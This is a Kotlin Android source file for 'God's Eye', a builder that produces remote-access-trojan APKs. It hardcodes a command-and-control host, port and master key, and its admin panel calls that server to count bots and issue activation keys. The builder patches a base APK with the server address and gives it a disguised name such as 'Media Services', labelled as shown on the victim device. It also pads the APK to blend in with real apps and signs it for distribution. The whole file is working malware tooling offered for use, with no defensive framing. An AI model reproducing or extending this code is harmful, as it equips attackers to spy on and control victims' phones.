package com.godseye.generator

import android.app.Activity
import android.app.ProgressDialog
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.CheckBox
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.ProgressDialog
import android.widget.RelativeLayout
import android.widget.ScrollView
import android.widget.SeekBar
import android.widget.TextView
import android.widget.Toast
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL

class BuilderActivity : Activity() {

    // ── C2 config (hardcoded, not exposed in UI) ───────────────────────────
    private val C2_HOST    = "godseye.spcfy.eu"
    private val C2_PORT    = 26720
    private val C2_SCHEME  = "ws"
    private val MASTER_KEY = "GODSEYE-ADMIN-2026"

    // ── View state ─────────────────────────────────────────────────────────
    private var iconFile: File?  = null
    private val PICK_ICON        = 0xE1

    // ── Fields kept as class members for cross-method access ───────────────
    private lateinit var status: TextView

    // ═══════════════════════════════════════════════════════════════════════
    // Lifecycle
    // ═══════════════════════════════════════════════════════════════════════

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)

        // Cache default icon once
        try {
            val icon = packageManager.getApplicationIcon(packageName)
            if (icon is BitmapDrawable) {
                val f = File(cacheDir, "default_icon.png")
                FileOutputStream(f).use { icon.bitmap.compress(Bitmap.CompressFormat.PNG, 100, it) }
                iconFile = f
            }
        } catch (_: Throwable) {}

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            showPermissionScreen(); return
        }
        showActivationScreen()
    }

    override fun onActivityResult(req: Int, res: Int, data: Intent?) {
        super.onActivityResult(req, res, data)
        if (req == PICK_ICON && res == RESULT_OK) {
            data?.data?.let { uri ->
                try {
                    val f = File(cacheDir, "icon.png")
                    contentResolver.openInputStream(uri)?.use { i -> FileOutputStream(f).use { o -> i.copyTo(o) } }
                    iconFile = f
                    // Update label — handled per-screen via callback
                    onIconPicked?.invoke(f)
                } catch (t: Throwable) { onIconPicked?.invoke(null) }
            }
        }
    }

    private var onIconPicked: ((File?) -> Unit)? = null

    // ═══════════════════════════════════════════════════════════════════════
    // Shared style helpers  (matches zip exactly)
    // ═══════════════════════════════════════════════════════════════════════

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    private fun bg() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(12).toFloat()
        setColor(Color.parseColor("#0a0e07"))
        setStroke(dp(1), Color.parseColor("#1c3a1c"))
    }

    private fun bgBtn() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(8).toFloat()
        setColor(Color.parseColor("#00ff41"))
    }

    private fun bgOutlineBtn() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(8).toFloat()
        setColor(Color.TRANSPARENT)
        setStroke(dp(1), Color.parseColor("#00ff41"))
    }

    private fun bgDangerBtn() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(8).toFloat()
        setColor(Color.parseColor("#1a0005"))
        setStroke(dp(1), Color.parseColor("#ff0041"))
    }

    private fun bgSection() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(10).toFloat()
        setColor(Color.parseColor("#080c06"))
        setStroke(dp(1), Color.parseColor("#152015"))
    }

    private fun styleInput(et: EditText) {
        et.typeface = Typeface.MONOSPACE
        et.setTextColor(Color.parseColor("#00ff41"))
        et.setHintTextColor(Color.parseColor("#2a5a2a"))
        et.setBackgroundColor(Color.parseColor("#101810"))
        et.setPadding(dp(14), dp(14), dp(14), dp(14))
        et.textSize = 14f
    }

    /** Green monospace label above a field */
    private fun sectionLabel(text: String) = TextView(this).apply {
        this.text = text
        typeface = Typeface.MONOSPACE
        setTextColor(Color.parseColor("#00ff41"))
        textSize = 10f
        letterSpacing = 0.15f
        setPadding(0, dp(14), 0, dp(5))
    }

    /** Dim hint below a field */
    private fun hint(text: String) = TextView(this).apply {
        this.text = text
        typeface = Typeface.MONOSPACE
        setTextColor(Color.parseColor("#2a5a2a"))
        textSize = 10f
        setPadding(dp(2), dp(3), 0, 0)
    }

    /** Coloured section header bar ("— C2 CONNECTION") */
    private fun sectionHeader(text: String) = LinearLayout(this).apply {
        orientation = LinearLayout.HORIZONTAL
        gravity = Gravity.CENTER_VERTICAL
        layoutParams = LinearLayout.LayoutParams(MATCH, WRAP).apply { topMargin = dp(20); bottomMargin = dp(10) }

        val line = View(context).apply {
            setBackgroundColor(Color.parseColor("#00ff41"))
            layoutParams = LinearLayout.LayoutParams(dp(28), dp(2)).apply { rightMargin = dp(10) }
        }
        val label = TextView(context).apply {
            this.text = text
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 11f
            letterSpacing = 0.2f
        }
        addView(line); addView(label)
    }

    private val MATCH = ViewGroup.LayoutParams.MATCH_PARENT
    private val WRAP  = ViewGroup.LayoutParams.WRAP_CONTENT

    private fun field(hint: String, default: String = "", inputType: Int = InputType.TYPE_CLASS_TEXT) =
        EditText(this).apply {
            this.hint = hint
            if (default.isNotEmpty()) setText(default)
            this.inputType = inputType
            styleInput(this)
            layoutParams = LinearLayout.LayoutParams(MATCH, WRAP)
        }

    private fun solidBtn(label: String, h: Int = 50) = Button(this).apply {
        text = label
        typeface = Typeface.DEFAULT_BOLD
        setTextColor(Color.parseColor("#050805"))
        background = bgBtn()
        layoutParams = LinearLayout.LayoutParams(MATCH, dp(h)).apply { topMargin = dp(8) }
    }

    private fun outlineBtn(label: String, h: Int = 44) = Button(this).apply {
        text = label
        typeface = Typeface.MONOSPACE
        setTextColor(Color.parseColor("#00ff41"))
        background = bgOutlineBtn()
        layoutParams = LinearLayout.LayoutParams(MATCH, dp(h)).apply { topMargin = dp(8) }
    }

    private fun dangerBtn(label: String, h: Int = 44) = Button(this).apply {
        text = label
        typeface = Typeface.DEFAULT_BOLD
        setTextColor(Color.parseColor("#ff0041"))
        background = bgDangerBtn()
        layoutParams = LinearLayout.LayoutParams(MATCH, dp(h)).apply { topMargin = dp(8) }
    }

    private fun scrollRoot(): Pair<ScrollView, LinearLayout> {
        val inner = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(20), dp(20), dp(40))
        }
        val scroll = ScrollView(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
            addView(inner)
        }
        return scroll to inner
    }

    // ═══════════════════════════════════════════════════════════════════════
    // Permission screen
    // ═══════════════════════════════════════════════════════════════════════

    private fun showPermissionScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bg()
            setPadding(dp(25), dp(30), dp(25), dp(30))
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(MATCH, WRAP).apply {
                addRule(RelativeLayout.CENTER_IN_PARENT)
                setMargins(dp(24), 0, dp(24), 0)
            }
        }

        card.addView(TextView(this).apply {
            text = "PERMISSION REQUIRED"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041"))
            textSize = 18f; gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(16))
        })
        card.addView(TextView(this).apply {
            text = "God's Eye needs 'All files access' to save generated APKs to your Downloads folder."
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 12f; gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(24))
        })

        val btn = solidBtn("GRANT PERMISSION")
        btn.setOnClickListener {
            val i = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
            i.data = Uri.parse("package:$packageName")
            startActivity(i); finish()
        }
        card.addView(btn)
        root.addView(card)
        setContentView(root)
    }

    // ═══════════════════════════════════════════════════════════════════════
    // Activation / key gate   (matches zip UI)
    // ═══════════════════════════════════════════════════════════════════════

    private fun showActivationScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bg()
            setPadding(dp(30), dp(40), dp(30), dp(40))
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(MATCH, WRAP).apply {
                addRule(RelativeLayout.CENTER_IN_PARENT)
                setMargins(dp(28), 0, dp(28), 0)
            }
        }

        // Header
        card.addView(TextView(this).apply {
            text = "⚡  GOD'S EYE"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 26f; letterSpacing = 0.15f; gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(4))
        })
        card.addView(TextView(this).apply {
            text = "MADARA x-MD | INC."
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 11f; gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(32))
        })

        // Key input
        val keyF = field("Activation Key", inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD)
        card.addView(keyF)

        val statusTv = TextView(this).apply {
            text = ""
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041"))
            textSize = 12f; gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, 0)
        }

        val activateBtn = solidBtn("ACTIVATE", 52)
        activateBtn.setOnClickListener {
            val key = keyF.text.toString().trim()
            if (key.isBlank()) { statusTv.setTextColor(Color.parseColor("#ff0041")); statusTv.text = "[!] key required"; return@setOnClickListener }
            statusTv.setTextColor(Color.parseColor("#7aff9a")); statusTv.text = "[*] verifying…"
            activateBtn.isEnabled = false
            Thread {
                var isAdmin = key == MASTER_KEY
                var valid   = isAdmin
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify").openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$key"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        valid   = j.optBoolean("ok", false) || isAdmin
                        isAdmin = j.optBoolean("admin", false) || isAdmin
                    }
                } catch (_: Throwable) {
                    // offline fallback: master key still works
                }
                runOnUiThread {
                    activateBtn.isEnabled = true
                    when {
                        !valid   -> { statusTv.setTextColor(Color.parseColor("#ff0041")); statusTv.text = "[!] invalid activation key" }
                        isAdmin  -> showAdminPanel()
                        else     -> showBuilderScreen()
                    }
                }
            }.start()
        }

        card.addView(activateBtn)
        card.addView(statusTv)
        root.addView(card)
        setContentView(root)
    }

    // ═══════════════════════════════════════════════════════════════════════
    // Admin panel  (matches zip UI)
    // ═══════════════════════════════════════════════════════════════════════

    private fun showAdminPanel() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bg()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(MATCH, WRAP).apply {
                addRule(RelativeLayout.CENTER_IN_PARENT)
                setMargins(dp(20), 0, dp(20), 0)
            }
        }

        card.addView(TextView(this).apply {
            text = "ADMIN CONSOLE"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041"))
            textSize = 18f; letterSpacing = 0.1f; gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(20))
        })

        val statsText = TextView(this).apply {
            text = "Loading…"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 12f
            setPadding(0, 0, 0, dp(20))
        }

        val resultText = TextView(this).apply {
            text = ""
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 14f; gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, dp(10))
        }

        val genKeyBtn = solidBtn("GENERATE NEW KEY")
        val backBtn   = outlineBtn("← BACK TO LOGIN")

        card.addView(statsText)
        card.addView(genKeyBtn)
        card.addView(resultText)
        card.addView(backBtn)
        root.addView(card)
        setContentView(root)

        fun loadStats() {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/stats?master_key=$MASTER_KEY").openConnection() as HttpURLConnection
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    val j = JSONObject(conn.inputStream.bufferedReader().readText())
                    runOnUiThread {
                        statsText.text = "Total Keys : ${j.optInt("total_keys")}\n" +
                                         "Active Keys: ${j.optInt("active_keys")}\n\n" +
                                         "Total Bots : ${j.optInt("total_bots")}\n" +
                                         "Online Bots: ${j.optInt("online_bots")}"
                    }
                } catch (_: Throwable) { runOnUiThread { statsText.text = "[!] could not reach C2" } }
            }.start()
        }
        loadStats()

        genKeyBtn.setOnClickListener {
            genKeyBtn.isEnabled = false; genKeyBtn.text = "GENERATING…"
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/generate_key").openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"master_key":"$MASTER_KEY"}""".toByteArray()) }
                    val newKey = JSONObject(conn.inputStream.bufferedReader().readText()).optString("key")
                    runOnUiThread { resultText.text = "NEW KEY:\n$newKey"; genKeyBtn.text = "GENERATE NEW KEY"; genKeyBtn.isEnabled = true; loadStats() }
                } catch (_: Throwable) {
                    runOnUiThread { resultText.text = "[!] failed to generate"; genKeyBtn.text = "GENERATE NEW KEY"; genKeyBtn.isEnabled = true }
                }
            }.start()
        }
        backBtn.setOnClickListener { showActivationScreen() }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // Builder screen  —  UI matches screenshot sections exactly
    // ═══════════════════════════════════════════════════════════════════════

    private fun showBuilderScreen() {
        val (scroll, root) = scrollRoot()

        // ── Top header ────────────────────────────────────────────────────
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER
            setPadding(0, dp(8), 0, dp(16))
        }
        header.addView(TextView(this).apply {
            text = "⚡  GOD'S EYE  —  APK GENERATOR"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00bfff"))
            textSize = 19f; gravity = Gravity.CENTER
        })
        header.addView(TextView(this).apply {
            text = "MADARA x-MD | INC."
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 11f; gravity = Gravity.CENTER
            setPadding(0, dp(3), 0, 0)
        })
        root.addView(header)

        // ═════════════════════════════════════════════════════════════════
        // SECTION: APP IDENTITY
        // ═════════════════════════════════════════════════════════════════
        root.addView(sectionHeader("APP IDENTITY"))
        val idCard = sectionCard()

        idCard.addView(sectionLabel("App Name  (shown on victim device)"))
        val nameF = field("Media Services", "Media Services")
        idCard.addView(nameF)

        idCard.addView(sectionLabel("Package Name"))
        val pkgF = field("com.android.providers.ext", "com.godseye.rat")
        idCard.addView(pkgF)

        idCard.addView(sectionLabel("Version Name  (shown in Settings)"))
        val versionNameF = field("1.0", "1.0")
        idCard.addView(versionNameF)

        idCard.addView(sectionLabel("Version Code  (integer)"))
        val versionCodeF = field("1", "1", InputType.TYPE_CLASS_NUMBER)
        idCard.addView(versionCodeF)
        root.addView(idCard)

        // ═════════════════════════════════════════════════════════════════
        // SECTION: APP ICON
        // ═════════════════════════════════════════════════════════════════
        root.addView(sectionHeader("APP ICON"))
        val iconCard = sectionCard()

        val iconRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            layoutParams = LinearLayout.LayoutParams(MATCH, WRAP).apply { bottomMargin = dp(10) }
        }
        val iconPreview = ImageView(this).apply {
            layoutParams = LinearLayout.LayoutParams(dp(72), dp(72)).apply { rightMargin = dp(14) }
            scaleType = ImageView.ScaleType.CENTER_CROP
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE; cornerRadius = dp(14).toFloat()
                setColor(Color.parseColor("#101810")); setStroke(dp(1), Color.parseColor("#1c3a1c"))
            }
            // Show current icon if present
            if (iconFile != null) try {
                setImageBitmap(android.graphics.BitmapFactory.decodeFile(iconFile!!.absolutePath))
            } catch (_: Throwable) {}
        }

        val iconTextCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, WRAP, 1f)
        }
        val iconStatusTv = TextView(this).apply {
            text = if (iconFile != null) "No icon selected\n(will keep original)" else "No icon selected\n(will keep original)"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 11f
        }
        iconTextCol.addView(iconStatusTv)
        iconRow.addView(iconPreview); iconRow.addView(iconTextCol)
        iconCard.addView(iconRow)

        val pickBtn  = outlineBtn("📁  PICK PNG / JPG")
        pickBtn.setTextColor(Color.parseColor("#f0c040"))
        pickBtn.background = GradientDrawable().apply {
            shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
            setColor(Color.parseColor("#1a1200")); setStroke(dp(1), Color.parseColor("#f0c040"))
        }
        val clearBtn = dangerBtn("✕  CLEAR ICON")

        iconCard.addView(pickBtn)
        iconCard.addView(clearBtn)
        root.addView(iconCard)

        onIconPicked = { f ->
            if (f != null) {
                iconFile = f
                try { iconPreview.setImageBitmap(android.graphics.BitmapFactory.decodeFile(f.absolutePath)) } catch (_: Throwable) {}
                iconStatusTv.text = "Icon selected:\n${f.name}"
            } else {
                iconStatusTv.text = "[!] failed to load icon"
            }
        }
        pickBtn.setOnClickListener { startActivityForResult(Intent(Intent.ACTION_GET_CONTENT).apply { type = "image/*" }, PICK_ICON) }
        clearBtn.setOnClickListener {
            iconFile = null; iconPreview.setImageDrawable(null)
            iconStatusTv.text = "No icon selected\n(will keep original)"
        }

        // ═════════════════════════════════════════════════════════════════
        // SECTION: APK SIZE PADDING
        // ═════════════════════════════════════════════════════════════════
        root.addView(sectionHeader("APK SIZE PADDING"))
        val sizeCard = sectionCard()

        sizeCard.addView(TextView(this).apply {
            text = "Pad the APK to a specific size to blend in with real apps.\nUses incompressible pseudo-random bytes stored as assets/pad.bin.\n0 MB = no padding."
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 10f
            setPadding(0, 0, 0, dp(10))
        })

        val paddingCheck = CheckBox(this).apply {
            text = "Enable size padding"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            setTextSize(android.util.TypedValue.COMPLEX_UNIT_SP, 13f)
            buttonTintList = android.content.res.ColorStateList.valueOf(Color.parseColor("#00ff41"))
        }
        sizeCard.addView(paddingCheck)

        val sliderRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, dp(10), 0, 0)
            visibility = android.view.View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH, WRAP)
        }
        val seekBar = SeekBar(this).apply {
            max = 498                               // 2..500 MB → offset by 2
            progress = 23                           // default 25 MB
            progressTintList = android.content.res.ColorStateList.valueOf(Color.parseColor("#00ff41"))
            thumbTintList    = android.content.res.ColorStateList.valueOf(Color.parseColor("#00ff41"))
            layoutParams = LinearLayout.LayoutParams(0, WRAP, 1f)
        }
        val sizeLbl = TextView(this).apply {
            text = "25 MB"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 12f; gravity = Gravity.END
            layoutParams = LinearLayout.LayoutParams(dp(60), WRAP).apply { leftMargin = dp(10) }
        }
        fun seekMb() = seekBar.progress + 2
        seekBar.setOnSeekBarChangeListener(object : SeekBar.OnSeekBarChangeListener {
            override fun onProgressChanged(s: SeekBar?, p: Int, u: Boolean) { sizeLbl.text = "${seekMb()} MB" }
            override fun onStartTrackingTouch(s: SeekBar?) {}
            override fun onStopTrackingTouch(s: SeekBar?) {}
        })
        sliderRow.addView(seekBar); sliderRow.addView(sizeLbl)
        sizeCard.addView(sliderRow)
        root.addView(sizeCard)

        paddingCheck.setOnCheckedChangeListener { _, checked ->
            sliderRow.visibility = if (checked) android.view.View.VISIBLE else android.view.View.GONE
        }

        // ═════════════════════════════════════════════════════════════════
        // GENERATE button + status
        // ═════════════════════════════════════════════════════════════════
        val genBtn = solidBtn("▶  GENERATE APK", 56).apply {
            (layoutParams as LinearLayout.LayoutParams).topMargin = dp(24)
        }
        status = TextView(this).apply {
            text = "[idle]"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 11f; gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, 0)
        }
        root.addView(genBtn); root.addView(status)
        setContentView(scroll)

        // ── Generate click ─────────────────────────────────────────────
        genBtn.setOnClickListener {
            val host    = C2_HOST
            val port    = C2_PORT
            val scheme  = C2_SCHEME
            val name    = nameF.text.toString().trim().ifBlank { "GodsEye" }
            val pkg     = pkgF.text.toString().trim().ifBlank { "com.godseye.rat" }
            val verName = versionNameF.text.toString().trim().ifBlank { "1.0" }
            val verCode = versionCodeF.text.toString().trim().toIntOrNull() ?: 1
            val secret  = ""          // token derived server-side from genId
            val padMb   = if (paddingCheck.isChecked) seekMb() else 0

            if (!pkg.matches(Regex("^[a-zA-Z][a-zA-Z0-9_]*(\\.[a-zA-Z][a-zA-Z0-9_]*)+$"))) {
                status.setTextColor(Color.parseColor("#ff0041"))
                status.text = "[!] invalid package name"
                return@setOnClickListener
            }

            val pd = ProgressDialog(this).apply {
                setTitle("GOD'S EYE"); setCancelable(false)
            }

            genBtn.isEnabled = false
            Thread {
                val steps = listOf(
                    "Registering generator…",
                    "Loading base APK…",
                    "Patching manifest…",
                    "Applying icon & padding…",
                    "Signing APK…"
                )
                fun step(i: Int) = runOnUiThread { pd.setMessage(steps[i]); if (!pd.isShowing) pd.show() }
                fun stat(msg: String, color: String) = runOnUiThread {
                    pd.dismiss(); status.setTextColor(Color.parseColor(color)); status.text = msg; genBtn.isEnabled = true
                }

                try {
                    step(0)
                    val genId  = Identity.genId(this)
                    val genTok = Identity.genToken(this)
                    val tokHash = if (secret.isNotBlank()) Identity.sha256(secret) else Identity.sha256(genTok + "pwd")
                    register(host, port, genId, genTok, secret.ifBlank { "pwd" })

                    step(1)
                    val base = assets.open("base.apk").readBytes()

                    step(2)
                    val iconSet = iconFile?.let { IconForge.renderSet(this, it) } ?: emptyMap()
                    val spec = PatchSpec(host, port, "bot-${System.currentTimeMillis()}", genId, tokHash,
                        name, pkg, scheme, iconSet, verName, verCode)

                    step(3)
                    var patched = ApkPatcher.patch(base, spec, cacheDir)

                    // Size padding: inject random bytes as assets/pad.bin
                    if (padMb > 0) {
                        patched = injectPadding(patched, padMb)
                    }

                    step(4)
                    val unsigned = File(cacheDir, "unsigned.apk").apply { writeBytes(patched) }
                    val signed   = File(cacheDir, "signed.apk").apply { delete() }
                    val ok       = Signer.sign(this, unsigned, signed)
                    val finalApk = if (ok) signed else unsigned

                    val ts = System.currentTimeMillis()
                    val dl = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                        "${name}_${ts}.apk")
                    FileOutputStream(dl).use { it.write(finalApk.readBytes()) }

                    stat("[+] SUCCESS\n${dl.absolutePath}", "#00ff41")
                } catch (t: Throwable) {
                    stat("[!] FAILED: ${t.message}", "#ff0041")
                }
            }.start()
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // Helpers
    // ═══════════════════════════════════════════════════════════════════════

    /** Card container used in each section */
    private fun sectionCard() = LinearLayout(this).apply {
        orientation = LinearLayout.VERTICAL
        background  = bgSection()
        setPadding(dp(16), dp(14), dp(16), dp(16))
        layoutParams = LinearLayout.LayoutParams(MATCH, WRAP)
    }

    /** Inject random incompressible bytes as assets/pad.bin into an APK byte array */
    private fun injectPadding(apk: ByteArray, targetMb: Int): ByteArray {
        val targetBytes = targetMb.toLong() * 1024 * 1024
        val current     = apk.size.toLong()
        if (current >= targetBytes) return apk

        val padSize = (targetBytes - current).coerceAtMost(500L * 1024 * 1024).toInt()
        val pad = ByteArray(padSize).also { java.util.Random().nextBytes(it) }

        // Re-zip with pad.bin entry — reuse ApkPatcher's zip approach
        val bos = java.io.ByteArrayOutputStream()
        val zos = java.util.zip.ZipOutputStream(bos).apply { setLevel(0) } // store-only, incompressible
        val zis = java.util.zip.ZipInputStream(java.io.ByteArrayInputStream(apk))
        var entry = zis.nextEntry
        while (entry != null) {
            val data = zis.readBytes()
            val ne = java.util.zip.ZipEntry(entry.name).apply {
                method = java.util.zip.ZipEntry.STORED
                size   = data.size.toLong()
                compressedSize = data.size.toLong()
                crc    = java.util.zip.CRC32().also { c -> c.update(data) }.value
            }
            zos.putNextEntry(ne); zos.write(data); zos.closeEntry()
            entry = zis.nextEntry
        }
        zis.close()

        // Add pad.bin
        val pe = java.util.zip.ZipEntry("assets/pad.bin").apply {
            method = java.util.zip.ZipEntry.STORED
            size   = pad.size.toLong()
            compressedSize = pad.size.toLong()
            crc    = java.util.zip.CRC32().also { c -> c.update(pad) }.value
        }
        zos.putNextEntry(pe); zos.write(pad); zos.closeEntry()
        zos.finish(); zos.close()
        return bos.toByteArray()
    }

    private fun register(host: String, port: Int, genId: String, token: String, pwd: String) {
        try {
            val conn = URL("http://$host:$port/api/generator/register").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"; conn.doOutput = true
            conn.connectTimeout = 8_000; conn.readTimeout = 8_000
            conn.setRequestProperty("content-type", "application/json")
            conn.outputStream.use { it.write("""{"gen_id":"$genId","token":"$token","pwd":"$pwd"}""".toByteArray()) }
            conn.responseCode
        } catch (_: Throwable) {}
    }
}
